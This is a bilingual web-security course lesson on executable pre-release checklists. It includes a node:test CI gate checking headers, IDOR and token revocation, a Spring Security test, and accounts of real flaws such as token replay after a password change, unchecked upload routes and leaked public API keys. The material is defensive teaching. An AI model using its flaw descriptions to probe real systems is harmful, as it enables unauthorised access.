<p>Two practical notes on <code>OPS-04</code> above: first, the <code>hardened</code> Dockerfile in Demo 3 is a <strong>simplified single-stage illustration</strong> — in a real Next.js project, <code>next build</code> needs <code>devDependencies</code>, so production uses a <strong>multi-stage Dockerfile</strong> (the builder stage installs <code>devDependencies</code> and runs <code>next build</code>; the final runtime stage uses <code>--omit=dev</code> or Next.js <code>standalone</code> output and switches to <code>USER node</code>). Second, notice why <code>OPS-04</code> reads the <strong>last</strong> <code>USER</code> line (<code>userLines.at(-1)</code>): a naive regex like <code>/^USER&#92;s+(?!root&#92;b)/m</code> only checks whether <em>some</em> non-root <code>USER</code> appears anywhere and would falsely PASS if a Dockerfile wrote <code>USER node</code> and then switched back to <code>USER root</code> at the end.</p>

<p>Now take the final leap from "script I remember to run" to <strong>automated CI security gate</strong>. Node.js ships with a built-in test runner (<code>node:test</code>) and strict assertions (<code>node:assert/strict</code>) — zero extra packages required. Quick syntax note: <code>test.before(...)</code> starts our local test server once before the suite runs, <code>test.after(...)</code> closes it even if a test fails, and <code>assert.equal(actual, expected)</code> fails the test with a non-zero exit code (blocking the GitHub Actions merge) the moment any invariant breaks.</p>

<pre><code class="language-javascript"><span class="tok-comment">// chay/sec-10-1-checklist/04-pre-release-gate.mjs</span>
<span class="tok-comment">// Turning checklist items into an automated CI gate using built-in node:test (zero deps).</span>
import test from 'node:test';
import assert from 'node:assert/strict';
import http from 'node:http';
import crypto from 'node:crypto';

const PORT = 18553;
const ORDERS = { '2001': { ownerId: 'u-101', note: 'An booking' }, '2002': { ownerId: 'u-102', note: 'Binh booking' } };
const TOKENS = new Map([['tok-an', { userId: 'u-101', version: 2 }]]);
const USER_VERSION = { 'u-101': 2 };

function startGateTarget() {
  const server = http.createServer((req, res) =&gt; {
    const url = new URL(req.url, 'http://127.0.0.1');
    res.setHeader('X-Content-Type-Options', 'nosniff');
    res.setHeader('X-Frame-Options', 'DENY');
    res.setHeader('Referrer-Policy', 'strict-origin-when-cross-origin');

    const auth = req.headers.authorization || '';
    const token = auth.startsWith('Bearer ') ? auth.slice(7) : '';
    const session = TOKENS.get(token);

    if (url.pathname.startsWith('/api/orders/')) {
      if (!session || session.version !== USER_VERSION[session.userId]) {
        res.writeHead(401, { 'content-type': 'application/json' });
        return res.end(JSON.stringify({ error: 'UNAUTHENTICATED_OR_REVOKED' }));
      }
      const order = ORDERS[url.pathname.split('/').pop()];
      if (!order || order.ownerId !== session.userId) {
        res.writeHead(403, { 'content-type': 'application/json' });
        return res.end(JSON.stringify({ error: 'FORBIDDEN' }));
      }
      res.writeHead(200, { 'content-type': 'application/json' });
      return res.end(JSON.stringify(order));
    }

    if (url.pathname === '/api/internal-health') {
      const provided = Buffer.from(String(req.headers['x-internal-token'] || ''));
      const expected = Buffer.from('ci-secret-token-2026');
      const ok = provided.length === expected.length &amp;&amp; crypto.timingSafeEqual(provided, expected);
      res.writeHead(ok ? 200 : 401, { 'content-type': 'application/json' });
      return res.end(JSON.stringify({ ok }));
    }

    res.writeHead(404, { 'content-type': 'application/json' });
    res.end(JSON.stringify({ error: 'NOT_FOUND' }));
  });
  return server;
}

const server = startGateTarget();
const base = &#96;http://127.0.0.1:&#36;{PORT}&#96;;

test.before(async () =&gt; {
  await new Promise((resolve) =&gt; server.listen(PORT, '127.0.0.1', resolve));
});

test.after(() =&gt; {
  server.close();
});

test('GATE-01: Baseline security headers present and X-Powered-By absent', async () =&gt; {
  const res = await fetch(&#96;&#36;{base}/api/orders/2001&#96;);
  assert.equal(res.headers.get('x-content-type-options'), 'nosniff');
  assert.equal(res.headers.get('x-frame-options'), 'DENY');
  assert.equal(res.headers.get('x-powered-by'), null);
});

test('GATE-02: Unauthenticated request to order endpoint returns 401', async () =&gt; {
  const res = await fetch(&#96;&#36;{base}/api/orders/2001&#96;);
  assert.equal(res.status, 401);
});

test('GATE-03: IDOR check denies reading another user order with 403', async () =&gt; {
  const res = await fetch(&#96;&#36;{base}/api/orders/2002&#96;, {
    headers: { authorization: 'Bearer tok-an' },
  });
  assert.equal(res.status, 403);
});

test('GATE-04: Internal endpoint rejects wrong token and accepts timingSafeEqual match', async () =&gt; {
  const bad = await fetch(&#96;&#36;{base}/api/internal-health&#96;, {
    headers: { 'x-internal-token': 'wrong' },
  });
  assert.equal(bad.status, 401);
  const good = await fetch(&#96;&#36;{base}/api/internal-health&#96;, {
    headers: { 'x-internal-token': 'ci-secret-token-2026' },
  });
  assert.equal(good.status, 200);
});</code></pre>

<p>Run <code>node --test --test-reporter=spec chay/sec-10-1-checklist/04-pre-release-gate.mjs</code>:</p>
<div class="out">✔ GATE-01: Baseline security headers present and X-Powered-By absent (15.815708ms)
✔ GATE-02: Unauthenticated request to order endpoint returns 401 (1.491ms)
✔ GATE-03: IDOR check denies reading another user order with 403 (2.901ms)
✔ GATE-04: Internal endpoint rejects wrong token and accepts timingSafeEqual match (3.241167ms)
ℹ tests 4
ℹ suites 0
ℹ pass 4
ℹ fail 0
ℹ cancelled 0
ℹ skipped 0
ℹ todo 0
ℹ duration_ms 108.00925</div>

<p>Not every check needs to run on every keystroke. Map your commands onto four natural engineering cadences so security stays fast instead of annoying:</p>

<div class="lz-map">
<div class="lz-node"><span class="lz-badge">1</span><div class="lz-nbody"><div class="lz-ntitle">Every commit (local pre-commit, &lt; 3 seconds)</div><div class="lz-nsub">Run secret detection (<code>gitleaks protect --staged</code>) and <code>.gitignore</code> / <code>NEXT_PUBLIC_*</code> checks so credentials never enter Git history.</div></div></div>
<div class="lz-node"><span class="lz-badge">2</span><div class="lz-nbody"><div class="lz-ntitle">Every Pull Request (GitHub Actions CI, 1–3 minutes)</div><div class="lz-nsub">Run your static checklist script, <code>node:test</code> auth/IDOR/header gates (<a href="/courses/web-security/learn?lessonSlug=sec-3-4-test-quyen">Lesson 3.4</a>), lockfile check, and <code>npm audit</code> (plus Semgrep/CodeQL from <a href="/courses/web-security/learn?lessonSlug=sec-10-2-cong-cu">Lesson 10.2</a>).</div></div></div>
<div class="lz-node"><span class="lz-badge">3</span><div class="lz-nbody"><div class="lz-ntitle">Every release (staging behind nginx &amp; HTTPS)</div><div class="lz-nsub">Run live <code>curl</code> checks for HSTS/CSP/<code>Secure</code> cookies, CORS rejection, body-size limits, Docker non-root user, and redacted logs.</div></div></div>
<div class="lz-node"><span class="lz-badge">4</span><div class="lz-nbody"><div class="lz-ntitle">Weekly / Monthly maintenance</div><div class="lz-nsub">Review Dependabot/Renovate PRs, test a real backup restore into a scratch DB (<a href="/courses/web-security/learn?lessonSlug=sec-9-4-sao-luu">Lesson 9.4</a>), verify alert channels still fire, and audit new routes manually (<a href="/courses/web-security/learn?lessonSlug=sec-10-3-ra-soat">Lesson 10.3</a>).</div></div></div>
</div>

<div class="pitfall co-tieu-de"><p><strong>Trap — running your checklist once before demo day and filing it away.</strong> Security decays on the very next commit. In the real student upload incident noted earlier, the codebase already had a comment saying dangerous files were rejected on every upload path — yet two newer presigned-URL routes were added later without going through that check. Treat every security bug you fix as a permanent new test or grep rule in CI so the same bug class can never quietly return.</p></div>

<h3>7. What actually works vs. common half-fixes people think are enough</h3>
<table>
<thead>
<tr><th>Common half-fix (looks secure, still leaks)</th><th>Why it is not enough</th><th>What actually works</th></tr>
</thead>
<tbody>
<tr><td>Adding <code>helmet()</code> in Express and ticking "Headers done"</td><td>Default <code>helmet()</code> does not know your app's CSP domains, does not fix <code>nginx</code> dropping headers, and does not cover Next.js responses</td><td>Configure explicit CSP + CORS allow-list AND verify final responses behind <code>nginx</code>/HTTPS with <code>curl -sI</code></td></tr>
<tr><td>Checking <code>NEXT_PUBLIC_*</code> only by reading <code>.env.example</code></td><td>Secrets can still be pasted into <code>.env.production</code>, <code>next.config</code> <code>env:</code>, or imported indirectly into a Client Component</td><td>Scan both source/env files AND compiled browser chunks in <code>.next/static/</code> before deploying</td></tr>
<tr><td>Running <code>npm audit</code> once and ignoring high advisories</td><td>A single run goes stale in days; meanwhile <code>npm audit fix --force</code> blindly can break production</td><td>Commit <code>package-lock.json</code>, use <code>npm ci --ignore-scripts</code> in CI/Docker, triage advisories (<a href="/courses/web-security/learn?lessonSlug=sec-8-1-npm-audit">Lesson 8.1</a>), and enable Dependabot/Renovate</td></tr>
<tr><td>Guarding routes only in Next.js <code>middleware.ts</code></td><td>Does not enforce record ownership (IDOR) and creates a single point of failure (<code>CVE-2025-29927</code>)</td><td>Verify session + role + record ownership inside every Server Action, Route Handler, and Express controller</td></tr>
<tr><td>Testing only "logged out &rarr; 401"</td><td>Passes even when User A can read User B's data, escalate <code>role</code>, or replay tokens after password change</td><td>Run automated role &times; endpoint matrix tests (401 anonymous, 403 other user, 401 revoked token, 200 owner)</td></tr>
<tr><td>Keeping a static Notion checklist for PR authors to tick</td><td>Under deadline pressure people tick boxes from memory without verifying</td><td>Require automated CI status checks (<code>npm run security:check</code> + <code>node:test</code>) and keep manual checklists short for logic bugs only</td></tr>
</tbody>
</table>

<h3>8. On the Spring Boot / Java side — and advanced variants</h3>
<p>If your internship or university project uses <strong>Spring Boot 3 + Spring Security 6</strong> (<a href="/courses/spring-boot">Spring Boot course</a>), the exact same "every checklist item has a runnable check" principle applies. Spring Security gives you strong defaults (CSRF protection for browser sessions, security headers like <code>X-Content-Type-Options: nosniff</code> and <code>X-Frame-Options: DENY</code>, BCrypt/Argon2 encoders), yet teams still misconfigure <code>permitAll()</code>, expose <code>/actuator/env</code>, or forget object-level ownership checks.</p>
<p>Quick Java annotation note before reading the code: <code>@SpringBootTest</code> boots your real application context, <code>@AutoConfigureMockMvc</code> injects <code>MockMvc</code> so you can send simulated HTTP requests without opening a network port, and <code>@WithMockUser(username = "u-101", roles = "STUDENT")</code> runs a single test as a specific authenticated user so you can assert <code>403 Forbidden</code> on another user's resource.</p>
<p><em>(Illustrative Java/YAML snippet — not executed in this Node.js environment; it mirrors Demos 2 and 4 above.)</em></p>
<pre><code class="language-java"><span class="tok-comment">// src/test/java/com/labflow/security/PreReleaseSecurityChecklistTest.java</span>
import org.junit.jupiter.api.Test;
import org.springframework.beans.factory.annotation.Autowired;
import org.springframework.boot.test.autoconfigure.web.servlet.AutoConfigureMockMvc;
import org.springframework.boot.test.context.SpringBootTest;
import org.springframework.security.test.context.support.WithMockUser;
import org.springframework.test.web.servlet.MockMvc;

import static org.springframework.test.web.servlet.request.MockMvcRequestBuilders.get;
import static org.springframework.test.web.servlet.result.MockMvcResultMatchers.header;
import static org.springframework.test.web.servlet.result.MockMvcResultMatchers.status;

@SpringBootTest
@AutoConfigureMockMvc
class PreReleaseSecurityChecklistTest {

  @Autowired
  private MockMvc mockMvc;

  <span class="tok-comment">// Assumes an API SecurityFilterChain with an AuthenticationEntryPoint (e.g. httpBasic / HttpStatusEntryPoint(401));</span>
  <span class="tok-comment">// default browser formLogin() redirects with 302 instead of 401.</span>
  @Test
  void unauthenticatedOrderRequestReturns401AndBaselineHeaders() throws Exception {
    mockMvc.perform(get("/api/orders/1001"))
        .andExpect(status().isUnauthorized())
        .andExpect(header().string("X-Content-Type-Options", "nosniff"))
        .andExpect(header().string("X-Frame-Options", "DENY"));
  }

  @Test
  @WithMockUser(username = "u-101", roles = "STUDENT")
  void studentCannotReadAnotherUsersOrderOrActuatorEnv() throws Exception {
    mockMvc.perform(get("/api/orders/1002"))
        .andExpect(status().isForbidden());
    <span class="tok-comment">// Expect 404 when management.endpoints.web.exposure.include=health (env not exposed);</span>
    <span class="tok-comment">// if env is exposed for ops, restrict it to ADMIN and assert isForbidden() (403).</span>
    mockMvc.perform(get("/actuator/env"))
        .andExpect(status().isNotFound());
  }
}</code></pre>
<p>Note two Spring Security details above: <code>isUnauthorized()</code> (<code>401</code>) assumes your API <code>SecurityFilterChain</code> configures an <code>AuthenticationEntryPoint</code> (such as <code>httpBasic</code>, <code>oauth2ResourceServer</code>, or <code>HttpStatusEntryPoint</code>) rather than default browser <code>formLogin()</code> (which redirects with <code>302</code>); and <code>/actuator/env</code> returns <code>404</code> when not exposed in production (if you do expose it for internal ops, lock it behind an admin role and assert <code>403</code>). Alongside that test class, your Spring Boot <code>application-prod.yml</code> checklist checks four settings explicitly (verifiable with <code>git grep</code>): <code>spring.web.error.include-stacktrace: never</code>, <code>spring.web.error.include-message: never</code> (both start with <code>server.error.</code> in Boot 3, and Boot 4 ignores that old name), <code>management.endpoints.web.exposure.include: health</code> (never <code>*</code> in production), and running dependency checks via Maven/Gradle plugins in CI.</p>

<p><strong>Three advanced checklist concepts senior engineers and interviewers expect you to know:</strong></p>
<ol>
<li><strong>OWASP ASVS (Application Security Verification Standard):</strong> While OWASP Top 10:2025 is an awareness list of the ten biggest risk categories, <strong>OWASP ASVS</strong> is the official, deeply detailed verification checklist grouped into three assurance levels: <strong>Level 1</strong> (baseline checks every web app should pass — mostly automatable and verifiable externally), <strong>Level 2</strong> (standard for apps handling sensitive user/business data, requiring code review and threat modelling), and <strong>Level 3</strong> (high-assurance banking/healthcare/critical systems).</li>
<li><strong>Scanning build outputs, not just source code:</strong> Source grep misses secrets injected at build time via environment variables or bundled by a dependency. Production teams also inspect compiled artifacts: grepping <code>.next/static/chunks/</code> for key prefixes and running <code>docker history --no-trunc</code> or inspecting image layers to prove <code>.env</code> never leaked into the final container.</li>
<li><strong>Limits of regex checklists (and why Layers 10.2 &amp; 10.3 exist):</strong> Simple regex rules are fast and zero-dependency, yet they miss multi-file data flows (e.g., tainted input passed through three helper functions into a SQL query) and business-logic flaws (e.g., applying a discount coupon twice or merging an unverified OAuth account). That is why a checklist is Step 1 of Chapter 10 — followed by AST/DAST scanners (ZAP, Semgrep, CodeQL in <a href="/courses/web-security/learn?lessonSlug=sec-10-2-cong-cu">Lesson 10.2</a>) and manual data-flow code review (<a href="/courses/web-security/learn?lessonSlug=sec-10-3-ra-soat">Lesson 10.3</a>).</li>
</ol>

<h3>How companies do this in practice</h3>
<p>In mature engineering teams — including software outsourcers and product companies you may join for OJT — security checklists are split cleanly between <strong>machines</strong> and <strong>humans</strong>:</p>
<ul>
<li><strong>Machines own the repeatable rules (CI required checks):</strong> Every Pull Request runs secret scanning, dependency auditing, lint/SAST rules, and automated integration tests for authentication, IDOR, headers, and cookie flags (<a href="/courses/devsecops">DevSecOps course</a>, <a href="/courses/github-actions">GitHub Actions course</a>). If any gate fails, the "Merge" button stays disabled.</li>
<li><strong>Humans own a short, sharp PR checklist (5–8 items):</strong> Instead of a 90-line spreadsheet nobody reads, PR templates ask only what machines struggle to verify: <em>"Did you add a new endpoint or Server Action? If yes, where is the ownership test? Did you add a new upload or external URL fetch? Did you change any role, cookie, or nginx rule?"</em></li>
<li><strong>Pre-release staging verification:</strong> Before promoting a release tag to production, a smoke script runs against staging behind the real reverse proxy/CDN to confirm TLS, HSTS, CSP, CORS, and alerting.</li>
</ul>

<h3>What interviewers will ask</h3>
<ol>
<li><strong>"Before deploying a new Node.js + Next.js feature to production, what security checks do you run?"</strong><br>
<em>Strong answer:</em> Group your answer into four layers rather than listing random buzzwords: (1) <em>code &amp; secrets</em> (no interpolated SQL/shell, sanitised HTML, no secrets in Git or <code>NEXT_PUBLIC_*</code>, <code>timingSafeEqual</code> for tokens), (2) <em>auth &amp; access control</em> (every new API route and Server Action verifies session + object ownership + allow-listed update fields, backed by an automated <code>401</code>/<code>403</code> test), (3) <em>runtime &amp; browser defence</em> (verify headers, cookie flags, CORS allow-list, body size limits, and safe 500 errors behind <code>nginx</code>/HTTPS), and (4) <em>supply chain &amp; ops</em> (lockfile + <code>npm audit</code> triage, non-root Docker container, redacted logs).</li>
<li><strong>"Why isn't checking authentication in Next.js <code>middleware.ts</code> enough?"</strong><br>
<em>Strong answer:</em> Two reasons: first, middleware runs at the route-matching edge and usually cannot verify fine-grained record ownership (IDOR/BOLA); second, putting security in a single layer violates defence in depth — as demonstrated by <code>CVE-2025-29927</code> (March 2025), any bypass or misconfigured matcher exposes the underlying Server Actions and Route Handlers unless each handler verifies authentication and authorisation itself.</li>
<li><strong>"Your team maintains a security checklist in Notion, yet an IDOR bug and a leaked API key still reached production. How would you fix the process?"</strong><br>
<em>Strong answer:</em> Move every automatable item out of Notion into CI: add pre-commit and CI secret scanning (plus scanning <code>NEXT_PUBLIC_*</code> / build chunks), require role &times; endpoint authorisation tests for every new route, and shrink the human PR checklist to a handful of design/logic questions. Every production bug fixed gets converted into a permanent regression test so it cannot return. (For more interview drills, continue to <a href="/courses/web-security/learn?lessonSlug=sec-10-4-phong-van">Lesson 10.4</a>.)</li>
</ol>

<h3>🧪 Practice (15–20 min)</h3>
<div class="callout ok">
<ol>
<li>Run all four demo scripts locally in order: <code>node chay/sec-10-1-checklist/01-static-code-checklist.mjs</code>, <code>node chay/sec-10-1-checklist/02-live-http-checklist.mjs</code>, <code>node chay/sec-10-1-checklist/03-nextjs-config-and-deps-checklist.mjs</code>, and <code>node --test --test-reporter=spec chay/sec-10-1-checklist/04-pre-release-gate.mjs</code>. Confirm every hardened target passes 100%.</li>
<li>Make a local copy of <code>chay/sec-10-1-checklist/01-static-code-checklist.mjs</code> and add a new rule <code>CHK-08</code> that flags open redirects (e.g., <code>res.redirect(req.query</code>) or dynamic code execution (<code>eval(</code>). Add a vulnerable test file to <code>vulnDir</code> and a safe version to <code>safeDir</code>, then run the script to verify <code>CHK-08</code> fails on the vulnerable repo and passes on the hardened repo.</li>
<li>Make a local copy of <code>chay/sec-10-1-checklist/04-pre-release-gate.mjs</code> and add <code>GATE-05</code>: increment <code>USER_VERSION['u-101']</code> to simulate a password change, then assert that replaying <code>Bearer tok-an</code> against <code>/api/orders/2001</code> returns HTTP <code>401</code> with <code>UNAUTHENTICATED_OR_REVOKED</code>.</li>
<li>Run the <code>git grep</code> and <code>npm audit --omit=dev --audit-level=high</code> commands from Section 3 on one of your own Node/Next.js projects (such as your SWP391 or personal repo) and record at least two concrete findings or verified passes.</li>
</ol>
<p><strong>Done when:</strong> Your modified static scanner prints <code>Summary: 0/8 checks passed.</code> on the vulnerable tree and <code>Summary: 8/8 checks passed.</code> on the hardened tree, your modified <code>node:test</code> suite passes <code>5/5</code> tests including <code>GATE-05</code>, and you have run at least three checklist commands on your own repository.</p>
</div>

<h3>🗂 Key terms</h3>
<div class="kv-grid">
<div class="kv"><span class="k">Executable checklist</span><span class="v">A security checklist where every item is tied to a runnable command or test producing verifiable PASS/FAIL evidence instead of manual ticking.</span></div>
<div class="kv"><span class="k">Security gate</span><span class="v">An automated check in CI/CD (such as <code>node:test</code>, secret scan, or <code>npm audit</code>) that blocks merging or deploying when a security rule fails.</span></div>
<div class="kv"><span class="k">OWASP ASVS</span><span class="v">Application Security Verification Standard — OWASP's detailed checklist standard structured into Assurance Levels 1, 2, and 3.</span></div>
<div class="kv"><span class="k">Defence in depth</span><span class="v">Layering independent security controls (e.g., Next.js middleware + in-handler auth + DB ownership check) so one bypass does not cause full compromise.</span></div>
<div class="kv"><span class="k">Timing-safe comparison</span><span class="v">Comparing secrets/HMACs in constant time (<code>crypto.timingSafeEqual</code>) so attackers cannot infer characters from tiny response-time differences.</span></div>
<div class="kv"><span class="k">Regression test</span><span class="v">An automated test written after fixing a vulnerability to guarantee the exact same flaw never slips back in a future release.</span></div>
<div class="kv"><span class="k">Pre-release verification</span><span class="v">Runtime checks run against a live staging environment (behind real HTTPS and <code>nginx</code>) immediately before promoting code to production.</span></div>
</div>

<h3>📌 Summary</h3>
<ul>
<li>A security checklist read from memory is theatre; every item must map to a runnable verification command with a clear <code>PASS</code>/<code>FAIL</code> signal.</li>
<li>Cover all six layers of a Node + Next.js stack: input/XSS, auth &amp; access control, browser/headers/Next.js, server-side/errors, secrets/deps/Docker, and logging/backups.</li>
<li>Pair static scanning (fast grep/script checks for dangerous sinks and secrets) with live runtime HTTP probes (IDOR, mass assignment, cookie flags, CORS, body limits, session revocation).</li>
<li>Never treat Next.js <code>middleware.ts</code> as your only authorisation barrier (<code>CVE-2025-29927</code>); always verify sessions and record ownership inside every Route Handler and Server Action.</li>
<li>Always verify security headers and <code>Secure</code> cookies against the real <code>nginx</code> + HTTPS layer, not only on <code>localhost</code>.</li>
<li>Promote repeatable checklist commands into automated <code>node:test</code> CI gates so every future Pull Request is verified automatically before merge.</li>
</ul>

<a class="link-card" href="/courses/web-security/learn?lessonSlug=sec-10-2-cong-cu">
  <span class="lc-ico">🔎</span>
  <span class="lc-body"><span class="lc-title">Next lesson: 10.2 — Scanners: ZAP, Semgrep, CodeQL</span><span class="lc-sub">Go beyond regex checklists with AST-aware static analysis (Semgrep, CodeQL) and dynamic scanning (OWASP ZAP), plus handling false positives.</span></span>
</a>
<a class="link-card" href="/courses/devsecops">
  <span class="lc-ico">🛡️</span>
  <span class="lc-body"><span class="lc-title">Related course: DevSecOps — Security in CI/CD</span><span class="lc-sub">Wire security gates, secret scanners, container checks, and automated policies directly into your delivery pipeline.</span></span>
</a>
<a class="link-card" href="/courses/nextjs">
  <span class="lc-ico">⚡</span>
  <span class="lc-body"><span class="lc-title">Related course: Next.js — The React Framework</span><span class="lc-sub">Review App Router, Server Actions, Middleware, and production configuration patterns you harden in this checklist.</span></span>
</a>
<a class="link-card" href="https://owasp.org/Top10/2025/" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">OWASP Top 10:2025 — Official Standard</span><span class="lc-sub">Check the current ten risk categories (including A03:2025 Supply Chain Failures and A10:2025 Mishandling of Exceptional Conditions) mapped throughout this checklist.</span></span>
</a>
<a class="link-card" href="https://cheatsheetseries.owasp.org/cheatsheets/Nodejs_Security_Cheat_Sheet.html" target="_blank" rel="noopener">
  <span class="lc-ico">📘</span>
  <span class="lc-body"><span class="lc-title">OWASP Node.js Security Cheat Sheet</span><span class="lc-sub">Official OWASP hardening guide for Node.js applications covering headers, payload limits, error handling, and safe APIs.</span></span>
</a>
<a class="link-card" href="https://expressjs.com/en/advanced/best-practice-security.html" target="_blank" rel="noopener">
  <span class="lc-ico">🧭</span>
  <span class="lc-body"><span class="lc-title">Express — Production Best Practices: Security</span><span class="lc-sub">Official Express checklist for TLS, Helmet, cookies, rate limiting, disabling X-Powered-By, and dependency hygiene.</span></span>
</a>
<a class="link-card" href="https://nodejs.org/api/test.html" target="_blank" rel="noopener">
  <span class="lc-ico">🧪</span>
  <span class="lc-body"><span class="lc-title">Node.js Official Docs — Built-in Test Runner (node:test)</span><span class="lc-sub">Reference for turning security checklist invariants into zero-dependency CI gates using node:test and node:assert.</span></span>
</a>
</div>

<div class="ml-vi">
<span class="eyebrow">Chương 10 · Bài 10.1 · Rà soát bảo mật cho dự án của bạn</span>
<h2>Checklist bảo mật vô dụng nếu chỉ tick bằng trí nhớ — mỗi mục phải có một lệnh kiểm</h2>
<p class="lead">Suốt từ Chương 1 đến Chương 9, bạn đã hiểu cách SQL injection, XSS, IDOR, lỗi phiên đăng nhập, CORS, SSRF, lộ bí mật, thư viện độc hại và log mù xảy ra rồi tự tay vá từng lỗi. Nhưng tới lúc chạy hạn nộp đồ án SWP391, chuẩn bị deploy phiên bản mới của hệ thống Node + Next.js + nginx lên VPS, hay mở Pull Request khi đi OJT, không ai nhớ nổi cùng lúc hai mươi lăm quy tắc bảo mật. Trong bài này, bạn sẽ xây dựng một <strong>checklist bảo mật thực thi được</strong> (<em>executable security checklist</em>) nơi MỖI mục đều gắn với một lệnh kiểm cụ thể (<code>git grep</code>, <code>curl</code>, <code>npm</code>, <code>docker</code> và script Node.js thuần), chạy bốn demo kiểm tự động ngay trên máy, rồi biến chúng thành cổng kiểm soát CI bằng <code>node:test</code> có sẵn của Node.</p>

<h3>1. Vì sao checklist trên giấy thường thất bại — và quy tắc của phi công</h3>
<p>Hãy liên tưởng tới <strong>danh sách kiểm trước khi cất cánh (pre-flight checklist) của phi công</strong>. Ngay cả cơ trưởng hai mươi năm kinh nghiệm cũng không bao giờ dựa vào trí nhớ và không bao giờ tick ô bằng câu <em>"hôm qua tôi nhớ đã gạt cần rồi."</em> Mọi dòng trên checklist buồng lái đều bắt buộc phải nhìn vào một công tắc thật hoặc một đồng hồ đo thật — mức nhiên liệu, áp suất thuỷ lực, đèn cảnh báo. Một checklist bảo mật viết trên Notion hỏi chung chung <em>"Mọi API đã phân quyền chưa?"</em> mà không có lệnh kiểm chứng chỉ là giấy tờ cho đẹp. Ngược lại, một <strong>checklist thực thi được</strong> biến mỗi câu hỏi thành một chiếc đồng hồ đo: bạn chạy lệnh, kết quả trả ra <code>PASS</code> (đạt) hay <code>FAIL</code> (trượt) kèm tên tệp, số dòng hoặc mã trạng thái HTTP thật.</p>
<p>Tình huống đời thật rất quen: nhóm bạn dựng xong ứng dụng Node + Express + Prisma + Next.js chạy trong Docker sau <code>nginx</code>. Ngày ra mắt, bạn đã kiểm kỹ route đăng nhập, bật header bảo mật, và chắc chắn <code>.env</code> nằm trong <code>.gitignore</code>. Hai tuần sau, trước buổi bảo vệ hoặc cuối sprint, một thành viên thêm vội route upload mới, dán tạm khoá API bên thứ ba vào biến <code>NEXT_PUBLIC_*</code> cho widget chạy kịp, hoặc thêm một khối <code>location</code> mới trong <code>nginx</code>. <strong>Nếu bạn không chạy lại checklist bằng lệnh sau những sửa đổi đó thì sao?</strong> Ứng dụng vẫn build xanh, bài test tính năng vẫn qua hết, và một lỗ hổng mới âm thầm lên thẳng production.</p>

<div class="lz-flow">
<div class="lz-step"><span class="lz-k">Bước 1</span><span class="lz-t">Quét tĩnh mã nguồn &amp; bí mật</span><span class="lz-d">Quét mã nguồn, <code>.env*</code> và <code>.gitignore</code> để bắt các điểm rơi nguy hiểm (<code>&#36;queryRawUnsafe</code>, <code>dangerouslySetInnerHTML</code>, <code>exec</code>, bí mật trong <code>NEXT_PUBLIC_</code>, so sánh token bằng <code>===</code>).</span></div>
<div class="lz-step"><span class="lz-k">Bước 2</span><span class="lz-t">Kiểm thư viện &amp; cấu hình build</span><span class="lz-d">Kiểm tính toàn vẹn lockfile, cảnh báo <code>npm audit</code>, cấu hình cứng hoá <code>next.config</code> và chuẩn không chạy <code>root</code> trong <code>Dockerfile</code>.</span></div>
<div class="lz-step"><span class="lz-k">Bước 3</span><span class="lz-t">Thử trực tiếp HTTP &amp; phân quyền</span><span class="lz-d">Gửi request thật tới server cục bộ hoặc staging để kiểm chứng header, cờ cookie, chặn CORS lạ, IDOR trả <code>403</code>, chặn gán hàng loạt và thu hồi phiên.</span></div>
<div class="lz-step"><span class="lz-k">Bước 4</span><span class="lz-t">Kiểm tầng biên &amp; vận hành</span><span class="lz-d">Kiểm chứng lại trên tầng <code>nginx</code>/HTTPS thật, giới hạn kích thước body, log JSON đã che bí mật và diễn tập khôi phục bản sao lưu.</span></div>
<div class="lz-step"><span class="lz-k">Bước 5</span><span class="lz-t">Tự động hoá thành cổng CI</span><span class="lz-d">Đưa các lệnh lặp lại được vào <code>npm run security:check</code> và <code>node:test</code> để mọi Pull Request làm hỏng luật bảo mật đều bị chặn tự động.</span></div>
</div>

<div class="note-ct"><strong>Bài học từ sự cố thật của một dự án sinh viên đang chạy production:</strong> Trong một dự án web sinh viên thật đang vận hành, bốn phát hiện khác nhau cho thấy vì sao checklist có lệnh kiểm thắng tuyệt đối trí nhớ con người: (1) mã nguồn có hẳn comment khẳng định tệp nguy hiểm <em>"đã bị chặn ở mọi đường tải lên"</em>, nhưng hai luồng tạo URL ký sẵn (presigned URL) mới thêm lại ký nguyên <code>ContentType</code> do client khai mà không đi qua <code>assertSafeUploadType</code>, còn tuyến hoàn tất upload lại nhận cả key object của người khác — chứng minh comment không bao giờ thay được lệnh <code>grep</code> mọi chỗ gọi; (2) mọi đường đổi mật khẩu đều đã tăng <code>roleVersion</code> trong CSDL, nhưng không middleware xác thực REST hay route làm mới token nào đọc lại <code>roleVersion</code>, khiến token cũ vẫn dùng và gia hạn được tới 30 ngày — chỉ một lệnh kiểm chạy thật (đổi mật khẩu rồi gửi lại token cũ, bắt buộc nhận <code>401</code>) đã bắt ngay lỗi này; (3) khoá API bên thứ ba đặt ở <code>NEXT_PUBLIC_GIPHY_API_KEY</code> bị đóng cứng vào mã gửi xuống trình duyệt lúc build cho tới khi chuyển qua proxy phía backend; và (4) tuyến nội bộ <code>/role</code> so sánh <code>X-Internal-Token</code> bằng <code>===</code> thay vì <code>timingSafeEqual</code> — lỗi mà một luật grep tĩnh bắt được trong chưa tới một giây.</div>

<h3>2. Góc kẻ xấu: bốn sự cố thật mà một checklist có lệnh kiểm đã có thể chặn sớm</h3>
<p>Kẻ tấn công hiếm khi phải tốn công tìm lỗ hổng zero-day phức tạp khi lỗi cấu hình, thư viện cũ chưa vá hay thiếu chốt phân quyền nằm ngay trước mắt. Bốn vụ việc thật có nguồn rõ ràng cho thấy cái giá của việc bỏ sót hoặc chỉ kiểm checklist bằng mắt:</p>
<ul>
<li><strong>Equifax (2017 — <code>CVE-2017-5638</code>, Apache Struts):</strong> Bản vá cho lỗ hổng nghiêm trọng của Apache Struts đã có nhiều tháng trước vụ lộ dữ liệu, nhưng một cổng web giải quyết khiếu nại vẫn chạy bản cũ. Báo cáo điều tra của Quốc hội Mỹ và GAO ghi nhận công cụ quét nội bộ đã bỏ sót đường dẫn ứng dụng dính lỗ hổng, đồng thời chứng chỉ TLS hết hạn làm mù hệ thống giám sát lưu lượng. <em>Bài học checklist:</em> lệnh kiểm phụ thuộc và bản vá phải phủ <strong>mọi</strong> dịch vụ và container đang chạy, không để lọt máy chủ góc khuất.</li>
